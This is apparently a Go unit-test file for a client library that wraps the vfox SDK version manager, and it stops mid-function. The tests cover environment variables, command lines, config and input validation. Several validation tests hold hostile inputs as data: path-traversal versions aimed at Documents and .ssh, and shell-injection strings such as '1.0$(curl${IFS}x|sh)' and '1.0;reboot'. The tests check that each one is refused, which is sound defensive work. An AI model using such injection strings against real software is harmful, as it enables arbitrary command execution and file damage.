// Copyright 2026 Han Li and contributors
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//   http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package vfox_test

import (
	"errors"
	"reflect"
	"strings"
	"testing"

	core "github.com/version-fox/vfox-plus/mygo/core"
	"github.com/version-fox/vfox-plus/mygo/core/vfox"
	"github.com/version-fox/vfox-plus/mygo/internal/testsupport"
)

func testConfig() vfox.VfoxLaunchConfig {
	return vfox.VfoxLaunchConfig{
		Executable: "/usr/local/bin/vfox",
		BaseEnvironment: map[string]string{
			"HOME": "/home/user", "PATH": "/usr/bin",
			"__VFOX_SHELL": "bash", "__VFOX_PID": "42", "__VFOX_CURTMPPATH": "/home/user/.vfox/tmp/x",
		},
		ExtraEnvironment: map[string]string{"VFOX_NODEJS_MIRROR": "https://mirror", "PATH": "/opt/bin"},
		NeutralDirectory: "/",
	}
}

func TestEnvironment(t *testing.T) {
	config := testConfig()
	environment := vfox.VfoxEnvironment(config, false)
	for _, key := range []string{"__VFOX_SHELL", "__VFOX_PID", "__VFOX_CURTMPPATH"} {
		if _, ok := environment[key]; ok {
			t.Errorf("%s must be removed", key)
		}
	}
	if environment["NO_COLOR"] != "1" || environment["HOME"] != "/home/user" {
		t.Errorf("got %#v", environment)
	}
	if environment["PATH"] != "/opt/bin" || environment["VFOX_NODEJS_MIRROR"] != "https://mirror" {
		t.Errorf("user variables must override inherited ones: %#v", environment)
	}
	if vfox.VfoxEnvironment(config, true)["__VFOX_SHELL"] != "bash" {
		t.Error("hook shell must be marked when asked to")
	}
}

// A machine of Windows takes the names of variables whatever their case: of
// `Path` of the application and `PATH` of the settings one is left, the setting,
// every time; a machine of another system keeps both.
func TestEnvironmentOfWindowsTakesNamesWhateverTheirCase(t *testing.T) {
	config := vfox.VfoxLaunchConfig{
		OS:               "windows",
		BaseEnvironment:  map[string]string{"Path": `C:\Windows`, "SystemRoot": `C:\Windows`, "__vfox_shell": "pwsh", "__VFOX_PID": "1", "No_Color": "0"},
		ExtraEnvironment: map[string]string{"PATH": `D:\tools`, "systemroot": `E:\Windows`, "Vfox_Nodejs_Mirror": "https://mirror"},
	}
	for round := range 50 {
		hook := round%2 == 0
		environment := vfox.VfoxEnvironment(config, hook)
		upper := map[string]int{}
		for key := range environment {
			upper[strings.ToUpper(key)]++
		}
		for key, count := range upper {
			if count != 1 {
				t.Fatalf("round %d: %s is there %d times: %v", round, key, count, environment)
			}
		}
		want := 4
		if hook {
			want = 5
		}
		if environment["PATH"] != `D:\tools` || environment["systemroot"] != `E:\Windows` || environment["NO_COLOR"] != "1" ||
			environment["Vfox_Nodejs_Mirror"] != "https://mirror" || len(environment) != want {
			t.Fatalf("round %d: %v", round, environment)
		}
		// The session of the shell that started the application does not go on, whatever its case.
		if _, ok := environment["__vfox_shell"]; ok || hook != (environment["__VFOX_SHELL"] == "bash") {
			t.Fatalf("round %d: %v", round, environment)
		}
	}
	config.OS = "linux"
	environment := vfox.VfoxEnvironment(config, false)
	if environment["Path"] != `C:\Windows` || environment["PATH"] != `D:\tools` || environment["__vfox_shell"] != "pwsh" ||
		environment["No_Color"] != "0" || environment["NO_COLOR"] != "1" {
		t.Errorf("a system that tells the names by their case: %v", environment)
	}
}

type discardListener struct{}

func (discardListener) Stdout([]byte) {}
func (discardListener) Stderr([]byte) {}

func TestQueriesRunInTheNeutralDirectory(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	version, err := cli.Version()
	if err != nil || version != "1.1.1" {
		t.Fatalf("got %q %v", version, err)
	}
	if len(runner.Invocations()) != 1 {
		t.Fatalf("got %d invocations", len(runner.Invocations()))
	}
	call := runner.Invocations()[0]
	if call.Executable != "/usr/local/bin/vfox" || call.WorkingDirectory != "/" || call.Streamed {
		t.Errorf("got %#v", call)
	}
	if call.Environment["NO_COLOR"] != "1" {
		t.Errorf("got %#v", call.Environment)
	}
}

func TestVersionRejectsGarbage(t *testing.T) {
	runner := testsupport.FixtureRunner()
	runner.On("--version", core.ProcessOutput{Stdout: "hello\n"})
	cli := vfox.NewClient(runner, testConfig())
	if _, err := cli.Version(); err == nil {
		t.Error("expected an error")
	}
}

func TestInstalledSdks(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	got, err := cli.InstalledSdks()
	if err != nil {
		t.Fatal(err)
	}
	want := []core.InstalledSdk{
		{Name: "maven", Versions: []string{"3.9.16", "3.8.9"}, Current: "3.9.16", HasCurrent: true},
		{Name: "mvn2"},
		{Name: "nodejs", Versions: []string{"24.11.1", "22.21.0"}, Current: "24.11.1", HasCurrent: true},
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("got %#v", got)
	}
}

func TestInstalledSdksEmpty(t *testing.T) {
	runner := testsupport.FixtureRunner().
		On("list", testsupport.FixtureOutput("list-empty", 1)).
		On("current", testsupport.FixtureOutput("current-empty", 0))
	cli := vfox.NewClient(runner, testConfig())
	got, err := cli.InstalledSdks()
	if err != nil || len(got) != 0 {
		t.Errorf("got %#v %v", got, err)
	}
}

func TestInstalledSdksFailure(t *testing.T) {
	runner := testsupport.FixtureRunner().
		On("list", core.ProcessOutput{ExitCode: 1, Stdout: "boom\n"})
	cli := vfox.NewClient(runner, testConfig())
	_, err := cli.InstalledSdks()
	var vfoxErr *vfox.VfoxError
	if !errors.As(err, &vfoxErr) || vfoxErr.Message != "boom" || vfoxErr.ExitCode != 1 {
		t.Errorf("got %#v", err)
	}
	if !reflect.DeepEqual(vfoxErr.Arguments, []string{"list"}) {
		t.Errorf("got %#v", vfoxErr.Arguments)
	}
}

func TestPluginInfo(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	info, err := cli.PluginInfo("nodejs")
	if err != nil || info.Version != "0.5.6" {
		t.Fatalf("got %#v %v", info, err)
	}
	call := runner.Invocations()[0]
	if !reflect.DeepEqual(call.Arguments[:3], []string{"info", "nodejs", "--format"}) {
		t.Errorf("got %q", call.Arguments)
	}
	if _, err := cli.PluginInfo("maven"); err == nil {
		t.Error("expected an error for output without fields")
	}
}

func TestSearchAndAvailable(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	versions, err := cli.SearchVersions("maven")
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, version := range versions {
		if version.Version == "3.9.16" {
			found = true
		}
	}
	if !found {
		t.Errorf("got %#v", versions)
	}
	plugins, err := cli.AvailablePlugins()
	if err != nil || len(plugins) != 45 {
		t.Errorf("got %d %v", len(plugins), err)
	}
}

func TestSearchPassesItsArgumentsToThePlugin(t *testing.T) {
	const temurin = "Available versions:\n - 21.0.12.1+1-tem (LTS) (installed)\n - 25.0.4+9-tem (LTS, JavaFX)\n"
	runner := testsupport.NewFakeProcessRunner().
		On("search java tem", core.ProcessOutput{Stdout: temurin}).
		On("search java", core.ProcessOutput{Stdout: "Available versions:\n - 25.0.2+10\n"})
	cli := vfox.NewClient(runner, testConfig())
	versions, err := cli.SearchVersions("java", "tem")
	if err != nil || len(versions) != 2 || versions[0].Version != "21.0.12.1+1-tem" || !versions[0].Installed || versions[1].Note != "LTS, JavaFX" {
		t.Fatalf("got %#v %v", versions, err)
	}
	if call := runner.Invocations()[0]; !reflect.DeepEqual(call.Arguments, []string{"search", "java", "tem"}) || call.WorkingDirectory != "/" {
		t.Errorf("got %#v", call)
	}
	if versions, err := cli.SearchVersions("java"); err != nil || len(versions) != 1 {
		t.Errorf("without an argument: %#v %v", versions, err)
	}
	if call := runner.Invocations()[1]; !reflect.DeepEqual(call.Arguments, []string{"search", "java"}) {
		t.Errorf("got %#v", call)
	}
}

func TestSearchRefusesArgumentsThatAreNotPlain(t *testing.T) {
	runner := testsupport.NewFakeProcessRunner()
	cli := vfox.NewClient(runner, testConfig())
	for _, argument := range []string{"", "-h", "--version", "a b", "tem\n", "tem\t", "a\x00b"} {
		if _, err := cli.SearchVersions("java", argument); err == nil {
			t.Errorf("%q should be refused", argument)
		}
	}
	if _, err := cli.SearchVersions("--all", "tem"); err == nil {
		t.Error("the plugin name is checked as before")
	}
	if len(runner.Invocations()) != 0 {
		t.Errorf("nothing runs for a bad argument: %v", runner.Invocations())
	}
}

func TestConfiguration(t *testing.T) {
	runner := testsupport.FixtureRunner().
		On("config proxy.url http://proxy:8080", core.ProcessOutput{}).
		On("config --unset proxy.url", core.ProcessOutput{})
	cli := vfox.NewClient(runner, testConfig())
	entries, err := cli.ConfigEntries()
	if err != nil || len(entries) != 16 {
		t.Fatalf("got %d %v", len(entries), err)
	}
	if err := cli.SetConfig("proxy.url", "http://proxy:8080"); err != nil {
		t.Fatal(err)
	}
	if err := cli.UnsetConfig("proxy.url"); err != nil {
		t.Fatal(err)
	}
	var commands []string
	for _, call := range runner.Calls("config") {
		commands = append(commands, joinArgs(call.Arguments))
	}
	want := []string{"config --list", "config proxy.url http://proxy:8080", "config --unset proxy.url"}
	if !reflect.DeepEqual(commands, want) {
		t.Errorf("got %q", commands)
	}
}

func joinArgs(args []string) string {
	joined := ""
	for i, arg := range args {
		if i > 0 {
			joined += " "
		}
		joined += arg
	}
	return joined
}

func TestRejectedValue(t *testing.T) {
	runner := testsupport.FixtureRunner().
		On("config cache.availableHookDuration notaduration", testsupport.FixtureOutput("config-set-invalid-duration", 1))
	cli := vfox.NewClient(runner, testConfig())
	err := cli.SetConfig("cache.availableHookDuration", "notaduration")
	if err == nil || !strings.Contains(err.Error(), `time: invalid duration "notaduration"`) {
		t.Errorf("got %v", err)
	}
}

func TestEmptyFailureReportsExitCode(t *testing.T) {
	runner := testsupport.FixtureRunner().
		On("config --unset proxy.url", core.ProcessOutput{ExitCode: 3})
	cli := vfox.NewClient(runner, testConfig())
	if err := cli.UnsetConfig("proxy.url"); err == nil || err.Error() != "vfox exited with code 3" {
		t.Errorf("got %v", err)
	}
}

func TestInstallPath(t *testing.T) {
	runner := testsupport.FixtureRunner().
		On("info nodejs@24.11.1", testsupport.FixtureOutput("info-version-path", 0)).
		On("info nodejs@1.0.0", testsupport.FixtureOutput("info-version-not-installed", 0))
	cli := vfox.NewClient(runner, testConfig())
	path, ok, err := cli.InstallPath("nodejs", "24.11.1")
	if err != nil || !ok || path != "/tmp/vfox-sb/home/.vfox/cache/nodejs/v-24.11.1" {
		t.Errorf("got %q %v %v", path, ok, err)
	}
	if _, ok, err := cli.InstallPath("nodejs", "1.0.0"); err != nil || ok {
		t.Errorf("got %v %v", ok, err)
	}
}

func TestMissingExecutable(t *testing.T) {
	runner := testsupport.FixtureRunner()
	runner.SetMissingExecutable(true)
	cli := vfox.NewClient(runner, testConfig())
	_, err := cli.Version()
	var notFound *vfox.VfoxNotFoundError
	if !errors.As(err, &notFound) || notFound.Executable != "/usr/local/bin/vfox" {
		t.Errorf("got %#v", err)
	}
}

func TestInstallCommand(t *testing.T) {
	cli := vfox.NewClient(testsupport.FixtureRunner(), testConfig())
	command, err := cli.Install("nodejs", "24.11.1")
	if err != nil {
		t.Fatal(err)
	}
	if command.Operation != vfox.OperationInstall || command.Subject() != "nodejs@24.11.1" ||
		command.CommandLine() != "vfox install --yes nodejs@24.11.1" || command.WorkingDirectory != "" {
		t.Errorf("got %#v", command)
	}
	use, err := cli.InstallWithOptions("nodejs", "24.11.1", vfox.InstallOptions{Use: true})
	if err != nil || use.Operation != vfox.OperationInstallUse || use.CommandLine() != "vfox install --yes --use nodejs@24.11.1" {
		t.Errorf("got %#v %v", use, err)
	}
	reinstall, err := cli.InstallWithOptions("nodejs", "24.11.1", vfox.InstallOptions{Reinstall: true})
	if err != nil || reinstall.CommandLine() != "vfox install --yes --reinstall nodejs@24.11.1" {
		t.Errorf("got %#v %v", reinstall, err)
	}
}

func TestUseCommands(t *testing.T) {
	cli := vfox.NewClient(testsupport.FixtureRunner(), testConfig())
	command, err := cli.Use("nodejs", "24.11.1", core.UseScopeGlobal, "")
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(command.Arguments, []string{"use", "--global", "nodejs@24.11.1"}) || !command.RequiresHookEnvironment {
		t.Errorf("got %#v", command)
	}
	command, err = cli.Use("java", "21", core.UseScopeProject, "/work/app")
	if err != nil || command.WorkingDirectory != "/work/app" {
		t.Errorf("got %#v %v", command, err)
	}
	command, err = cli.UseWithOptions("java", "21", core.UseScopeProject, "/work/app", true)
	if err != nil || !reflect.DeepEqual(command.Arguments, []string{"use", "--project", "--unlink", "java@21"}) {
		t.Errorf("unlink project use: got %#v %v", command.Arguments, err)
	}
	if _, err := cli.UseWithOptions("java", "21", core.UseScopeGlobal, "", true); err == nil {
		t.Error("unlink is valid only for the project scope")
	}
	if _, err := cli.Use("java", "21", core.UseScopeProject, ""); err == nil {
		t.Error("project scope requires a directory")
	}
	if _, err := cli.Unuse("java", core.UseScopeProject, " "); err == nil {
		t.Error("project scope requires a directory")
	}
}

func TestOtherCommands(t *testing.T) {
	cli := vfox.NewClient(testsupport.FixtureRunner(), testConfig())
	unuse, _ := cli.Unuse("java", core.UseScopeGlobal, "")
	if !reflect.DeepEqual(unuse.Arguments, []string{"unuse", "--global", "java"}) {
		t.Errorf("got %q", unuse.Arguments)
	}
	uninstall, _ := cli.Uninstall("java", "21")
	if !reflect.DeepEqual(uninstall.Arguments, []string{"uninstall", "java@21"}) {
		t.Errorf("got %q", uninstall.Arguments)
	}
	// Since 1.1.1 vfox switches to another version on uninstall without the shell
	// hook, which the application therefore does not fake.
	if uninstall.RequiresHookEnvironment {
		t.Error("uninstall runs with the shell hook")
	}
	remove, _ := cli.RemovePlugin("java")
	if !reflect.DeepEqual(remove.Arguments, []string{"remove", "--yes", "java"}) {
		t.Errorf("got %q", remove.Arguments)
	}
	update, _ := cli.UpdatePlugin("java")
	if !reflect.DeepEqual(update.Arguments, []string{"update", "java"}) {
		t.Errorf("got %q", update.Arguments)
	}
	if all := cli.UpdateAllPlugins(); !reflect.DeepEqual(all.Arguments, []string{"update", "--all"}) || all.Subject() != "" {
		t.Errorf("got %#v", all)
	}
}

func TestLinkAliasDoctorCommands(t *testing.T) {
	cli := vfox.NewClient(testsupport.FixtureRunner(), testConfig())
	link, err := cli.Link("java", "17-system", "/opt/jdk-17", false)
	if err != nil || !reflect.DeepEqual(link.Arguments, []string{"link", "java@17-system", "/opt/jdk-17"}) || link.Operation != vfox.OperationLink {
		t.Errorf("got %#v %v", link, err)
	}
	force, err := cli.Link("java", "17-system", "/opt/jdk-17", true)
	if err != nil || !reflect.DeepEqual(force.Arguments, []string{"link", "--force", "java@17-system", "/opt/jdk-17"}) {
		t.Errorf("got %#v %v", force, err)
	}
	detect, err := cli.LinkDetect("java", false)
	if err != nil || !reflect.DeepEqual(detect.Arguments, []string{"link", "--detect", "java"}) || detect.Operation != vfox.OperationLinkDetect {
		t.Errorf("got %#v %v", detect, err)
	}
	detectYes, err := cli.LinkDetect("java", true)
	if err != nil || !reflect.DeepEqual(detectYes.Arguments, []string{"link", "--detect", "--yes", "java"}) {
		t.Errorf("got %#v %v", detectYes, err)
	}
	set, err := cli.AliasSet("java", "j17", "17.0.9-tem")
	if err != nil || !reflect.DeepEqual(set.Arguments, []string{"alias", "set", "java", "j17", "17.0.9-tem"}) || set.Operation != vfox.OperationAliasSet {
		t.Errorf("got %#v %v", set, err)
	}
	unset, err := cli.AliasUnset("java", "j17")
	if err != nil || !reflect.DeepEqual(unset.Arguments, []string{"alias", "unset", "java", "j17"}) || unset.Operation != vfox.OperationAliasUnset {
		t.Errorf("got %#v %v", unset, err)
	}
	// The alias of a task is what its title names; no other command has one.
	if set.Alias() != "j17" || unset.Alias() != "j17" || detect.Alias() != "" || (vfox.VfoxCommand{Operation: vfox.OperationAliasSet}).Alias() != "" {
		t.Errorf("the alias of the tasks: %q %q %q", set.Alias(), unset.Alias(), detect.Alias())
	}
	adopt, err := cli.DoctorAdopt("flutter", "3.47.0")
	if err != nil || !reflect.DeepEqual(adopt.Arguments, []string{"doctor", "--adopt", "flutter@3.47.0"}) || adopt.Operation != vfox.OperationDoctorAdopt {
		t.Errorf("got %#v %v", adopt, err)
	}
	if _, err := cli.Link("java", "17-system", " ", false); err == nil {
		t.Error("a directory is required to link")
	}
	// vfox resolves a relative folder from its own root, and a folder that starts with an option is not one.
	for _, path := range []string{"opt/jdk", "--force", "-x"} {
		if _, err := cli.Link("java", "17-system", path, false); err == nil {
			t.Errorf("a link to %q was made", path)
		}
	}
	if _, err := cli.AliasSet("java", "--bad", "1"); err == nil {
		t.Error("an alias must be a plain name")
	}
}

func TestDoctorAliasInfoQueries(t *testing.T) {
	cli := vfox.NewClient(testsupport.FixtureRunner(), testConfig())
	report, err := cli.DoctorReport("", "")
	if err != nil || !report.OK || len(report.Findings) != 0 {
		t.Errorf("got %#v %v", report, err)
	}
	aliases, err := cli.Aliases("")
	if err != nil || len(aliases) != 0 {
		t.Errorf("got %#v %v", aliases, err)
	}
	detail, err := cli.VersionDetail("nodejs", "")
	if err != nil || detail.Name != "nodejs" || detail.Version != "0.5.6" {
		t.Errorf("got %#v %v", detail, err)
	}
}

// TestDoctorReportOutsideOfAnActivatedShell reads what the real vfox answers to the
// application, which runs it outside of an activated shell: it exits with 1 and finds that
// its caller is not activated.
func TestDoctorReportOutsideOfAnActivatedShell(t *testing.T) {
	runner := testsupport.NewFakeProcessRunner().
		On("doctor --json", testsupport.FixtureOutput("doctor-json-not-activated", 1))
	report, err := vfox.NewClient(runner, testConfig()).DoctorReport("", "")
	if err != nil || !report.OK || report.Findings == nil || len(report.Findings) != 0 {
		t.Errorf("got %#v %v", report, err)
	}
}

func TestDoctorReportKeepsTheFindingsOfTheMachine(t *testing.T) {
	runner := testsupport.NewFakeProcessRunner().On("doctor --json java", core.ProcessOutput{
		ExitCode: 1,
		Stdout: `{"ok":false,"findings":[` +
			`{"id":"path.not-activated","severity":"error","message":"not activated"},` +
			`{"id":"sdk.link-dangling","severity":"error","sdk":"java","version":"17-system","message":"dangling"}]}`,
	})
	report, err := vfox.NewClient(runner, testConfig()).DoctorReport("java", "")
	if err != nil || report.OK || len(report.Findings) != 1 || report.Findings[0].ID != "sdk.link-dangling" {
		t.Errorf("got %#v %v", report, err)
	}
}

func TestDoctorReportFailures(t *testing.T) {
	healthy := testsupport.FixtureOutput("doctor-json", 0).Stdout
	for name, test := range map[string]struct {
		output core.ProcessOutput
		want   string
	}{
		"an error without a report":    {core.ProcessOutput{ExitCode: 1, Stderr: "nosuch not supported\n"}, "nosuch not supported"},
		"another exit code":            {core.ProcessOutput{ExitCode: 2, Stdout: healthy, Stderr: "crashed\n"}, "crashed"},
		"output that is not a report":  {core.ProcessOutput{Stdout: "No problems found.\n"}, "Unrecognised doctor output"},
		"an exit code and no output":   {core.ProcessOutput{ExitCode: 1}, "vfox exited with code 1"},
		"a signal that ended the call": {core.ProcessOutput{ExitCode: -15}, "vfox exited with code -15"},
	} {
		runner := testsupport.NewFakeProcessRunner().On("doctor --json", test.output)
		_, err := vfox.NewClient(runner, testConfig()).DoctorReport("", "")
		if err == nil || err.Error() != test.want {
			t.Errorf("%s: got %v, want %q", name, err, test.want)
		}
	}
}

func TestAddPlugin(t *testing.T) {
	cli := vfox.NewClient(testsupport.FixtureRunner(), testConfig())
	command, err := cli.AddPlugin("nodejs", "", "")
	if err != nil || !reflect.DeepEqual(command.Arguments, []string{"add", "nodejs"}) {
		t.Errorf("got %#v %v", command, err)
	}
	custom, err := cli.AddPlugin("", " https://x/p.zip ", "mine")
	if err != nil || !reflect.DeepEqual(custom.Arguments, []string{"add", "--source", "https://x/p.zip", "--alias", "mine"}) || custom.Sdk != "mine" {
		t.Errorf("got %#v %v", custom, err)
	}
	bySource, err := cli.AddPlugin("", "/p.lua", "")
	if err != nil || bySource.Sdk != "" {
		t.Errorf("got %#v %v", bySource, err)
	}
	if _, err := cli.AddPlugin("  ", "", ""); err == nil {
		t.Error("expected an error")
	}
}

func TestNameValidation(t *testing.T) {
	cli := vfox.NewClient(testsupport.FixtureRunner(), testConfig())
	for name, version := range map[string]string{"--all": "1", "java": "-1", "java2": "1 2", "java3": "a@b", "java4": ""} {
		if _, err := cli.Install(name, version); err == nil {
			t.Errorf("expected an error for %q %q", name, version)
		}
	}
	if !vfox.IsValidPluginName("my-sdk_2") || vfox.IsValidPluginName("-x") {
		t.Error("name validation is wrong")
	}
	if err := cli.SetConfig("proxy..url", "x"); err == nil {
		t.Error("expected an error for a malformed key")
	}
}

// vfox 1.1.0 takes plugin names and aliases that it cannot store: it writes the
// name as a bare key into .vfox.toml, where `+` makes the file unreadable for every
// later `vfox use` and `.` makes a table, and it looks a plugin up in lower case.
// No command hands vfox such a name; the names of versions, which vfox stores
// elsewhere, keep their rule.
func TestNoCommandHandsVfoxAPluginNameThatItCannotStore(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	cli.SetVersion("1.1.0")
	for _, name := range []string{"my+test", "my.test", "MyTest", "1abc", "a..b"} {
		for operation, call := range map[string]func() error{
			"add":                func() error { _, err := cli.AddPlugin(name, "", ""); return err },
			"add an alias":       func() error { _, err := cli.AddPlugin("", "/tmp/p.lua", name); return err },
			"add as":             func() error { _, err := cli.AddPlugin("nodejs", "", name); return err },
			"install":            func() error { _, err := cli.Install(name, "1.0.0"); return err },
			"use":                func() error { _, err := cli.Use(name, "1.0.0", core.UseScopeGlobal, ""); return err },
			"link":               func() error { _, err := cli.Link(name, "1.0.0", "/opt/x", false); return err },
			"remove":             func() error { _, err := cli.RemovePlugin(name); return err },
			"search":             func() error { _, err := cli.SearchVersions(name); return err },
			"info":               func() error { _, err := cli.PluginInfo(name); return err },
			"alias of a version": func() error { _, err := cli.AliasSet(name, "lts", "1.0.0"); return err },
		} {
			if err := call(); err == nil || !strings.HasPrefix(err.Error(), "Not a valid plugin name: ") && !strings.HasPrefix(err.Error(), "Not a valid alias: ") {
				t.Errorf("%s %q: %v", operation, name, err)
			}
		}
	}
	if calls := runner.Invocations(); len(calls) != 0 {
		t.Errorf("vfox ran: %+v", calls)
	}
	// What vfox stores well: a plugin of letters, digits, `_` and `-`, and the names
	// of versions, aliases of versions too, which vfox keeps in YAML.
	if command, err := cli.AddPlugin("", "/tmp/p.lua", "my_test-2"); err != nil || command.CommandLine() != "vfox add --source /tmp/p.lua --alias my_test-2" {
		t.Errorf("%+v %v", command, err)
	}
	if command, err := cli.AliasSet("java", "lts.21", "21.0.8+9-tem"); err != nil || command.CommandLine() != "vfox alias set java lts.21 21.0.8+9-tem" {
		t.Errorf("%+v %v", command, err)
	}
	if command, err := cli.Link("java", "21.0.8+9.system", "/opt/jdk", false); err != nil || command.CommandLine() != "vfox link java@21.0.8+9.system /opt/jdk" {
		t.Errorf("%+v %v", command, err)
	}
}

// vfox joins a version into the paths of its folders unchecked and removes one of
// them before it installs (version-fox/vfox#899): no command may name a version
// that is a path, whatever it does.
func TestAVersionThatIsAPathReachesNoCommand(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	for _, version := range []string{"x/../../../../Documents", "x?/../../../../.ssh", `x\..\..\Documents`, "..", ".", "a/b"} {
		for operation, call := range map[string]func() error{
			"install": func() error { _, err := cli.Install("testsdk", version); return err },
			"install and use": func() error {
				_, err := cli.InstallWithOptions("testsdk", version, vfox.InstallOptions{Use: true})
				return err
			},
			"reinstall": func() error {
				_, err := cli.InstallWithOptions("testsdk", version, vfox.InstallOptions{Reinstall: true})
				return err
			},
			"uninstall": func() error { _, err := cli.Uninstall("testsdk", version); return err },
			"use":       func() error { _, err := cli.Use("testsdk", version, core.UseScopeGlobal, ""); return err },
			"alias":     func() error { _, err := cli.AliasSet("testsdk", "a", version); return err },
			"link":      func() error { _, err := cli.Link("testsdk", version, "/opt/x", false); return err },
			"adopt":     func() error { _, err := cli.DoctorAdopt("testsdk", version); return err },
			"doctor":    func() error { _, err := cli.DoctorReport("testsdk", version); return err },
			"info":      func() error { _, err := cli.VersionDetail("testsdk", version); return err },
			"path":      func() error { _, _, err := cli.InstallPath("testsdk", version); return err },
		} {
			if err := call(); err == nil || err.Error() != "Not a valid version, as it is a path: "+version {
				t.Errorf("%s %q: %v", operation, version, err)
			}
		}
		if vfox.IsValidVersion(version) {
			t.Errorf("%q is a version", version)
		}
	}
	if calls := runner.Invocations(); len(calls) != 0 {
		t.Errorf("vfox ran: %+v", calls)
	}
	for _, version := range []string{"24.11.1", "21.0.8+9-tem", "latest", "...", "1..2"} {
		if !vfox.IsValidVersion(version) {
			t.Errorf("%q is no version", version)
		}
	}
}

// The contract says that a version holds no white space. The `\s` of Go's regular
// expressions is only [\t\n\f\r ], so that a no-break space, a vertical tab, NUL
// and the separators of lines passed for a version, which "Install missing" then
// queued, and vfox failed.
func TestAVersionWithWhiteSpaceOrAControlCharacterReachesNoCommand(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	for _, version := range []string{
		"1.0.0 x", "1.0.0\tx", "1.0.0\nx", "1.0.0 x", "1.0.0\vx", "1.0.0\x00x", "1.0.0\u0085x", "1.0.0 x",
		"1.0.0　x", "1.0.0\x1bx", "1.0.0\x7fx", "1.0.0@x", " 1.0.0", "1.0.0 ",
	} {
		if vfox.IsValidVersion(version) {
			t.Errorf("%q is a version", version)
		}
		for operation, call := range map[string]func() error{
			"install": func() error { _, err := cli.Install("testsdk", version); return err },
			"use":     func() error { _, err := cli.Use("testsdk", version, core.UseScopeGlobal, ""); return err },
			"alias":   func() error { _, err := cli.AliasSet("testsdk", "a", version); return err },
			"link":    func() error { _, err := cli.Link("testsdk", version, "/opt/x", false); return err },
			"doctor":  func() error { _, err := cli.DoctorReport("testsdk", version); return err },
		} {
			if err := call(); err == nil || err.Error() != "Not a valid version: "+version {
				t.Errorf("%s %q: %v", operation, version, err)
			}
		}
	}
	if calls := runner.Invocations(); len(calls) != 0 {
		t.Errorf("vfox ran: %+v", calls)
	}
	// A letter of another script is no white space.
	for _, version := range []string{"1.0.0-x", "8.0.0é", "21.0.8+9-tem", "latest"} {
		if !vfox.IsValidVersion(version) {
			t.Errorf("%q is no version", version)
		}
	}
}

// A plugin chooses what it calls a version, and the lines that the application writes for a person to paste into a
// terminal (`vfox exec …`) or to run in one carry it as it is: a version that a shell reads as more than a name, such as
// `1.0$(curl${IFS}x|sh)`, reaches no command, whatever the command does. The versions that real plugins give stay.
func TestAVersionThatAShellReadsAsMoreThanANameReachesNoCommand(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	rejected := []string{"1.0$(curl${IFS}x|sh)", "1.0`id`", "$HOME", "1.0;reboot", "1.0|sh", "1.0&calc", "1.0>x", "1.0<x"}
	for _, character := range strings.Split("$ ( ) ; | & < > ` ' \" \\ * ? ! { } [ ] #", " ") {
		rejected = append(rejected, "1.0"+character+"x", character+"1.0", "1.0"+character)
	}
	for _, version := range rejected {
		if vfox.IsValidVersion(version) {
			t.Errorf("%q is a version", version)
		}
		// A backslash makes a path, which has a message of its own.
		want := "Not a valid version: " + version
		if core.IsPath(version) {
			want = "Not a valid version, as it is a path: " + version
		}
		for operation, call := range map[string]func() error{
			"install":   func() error { _, err := cli.Install("testsdk", version); return err },
			"uninstall": func() error { _, err := cli.Uninstall("testsdk", version); return err },
			"use":       func() error { _, err := cli.Use("testsdk", version, core.UseScopeGlobal, ""); return err },
			"alias":     func() error { _, err := cli.AliasSet("testsdk", "a", version); return err },
			"link":      func() error { _, err := cli.Link("testsdk", version, "/opt/x", false); return err },
			"doctor":    func() error { _, err := cli.DoctorReport("testsdk", version); return err },
		} {
			if err := call(); err == nil || err.Error() != want {
				t.Errorf("%s %q: %v", operation, version, err)
			}
		}
	}
	if calls := runner.Invocations(); len(calls) != 0 {
		t.Errorf("vfox ran: %+v", calls)
	}
	// What the plugins give: letters of any script, digits, and . - _ + ~ : , between them.
	for _, version := range []string{
		"22.11.0", "v1.2.3", "21.0.5+11-tem", "3.13.0rc1", "2024.12.25-1", "jdk8u432-b06", "graalpy-community-24.1.0",
		"1.0.0_5", "0.1.0~beta", "1:2.3", "1.0,2", "8.0.0é", "latest", "lts", "...", "1..2",
	} {
		if !vfox.IsValidVersion(version) {
			t.Errorf("%q is no version", version)
		}
		if _, err := cli.Install("testsdk", version); err != nil {
			t.Errorf("install %q: %v", version, err)
		}
	}
}

func TestStart(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, testConfig())
	command, err := cli.Use("java", "21", core.UseScopeProject, "/work/app")
	if err != nil {
		t.Fatal(err)
	}
	process, err := cli.Start(command, discardListener{})
	if err != nil {
		t.Fatal(err)
	}
	if code := process.Wait(); code != 0 {
		t.Errorf("got %d", code)
	}
	call := runner.Invocations()[0]
	if !call.Streamed || call.WorkingDirectory != "/work/app" || call.Environment["__VFOX_SHELL"] != "bash" {
		t.Errorf("got %#v", call)
	}
	runner.SetMissingExecutable(true)
	if _, err := cli.Start(cli.UpdateAllPlugins(), discardListener{}); err == nil {
		t.Error("expected a not-found error")
	}
}

// A vfox older than the minimum is read from, and changes nothing.
func TestAnOutdatedVfoxIsOnlyRead(t *testing.T) {
	runner := testsupport.FixtureRunner()
	cli := vfox.NewClient(runner, vfox.DefaultLaunchConfig())
	cli.SetVersion("1.0.13")
	var outdated *vfox.OutdatedError
	checks := []error{
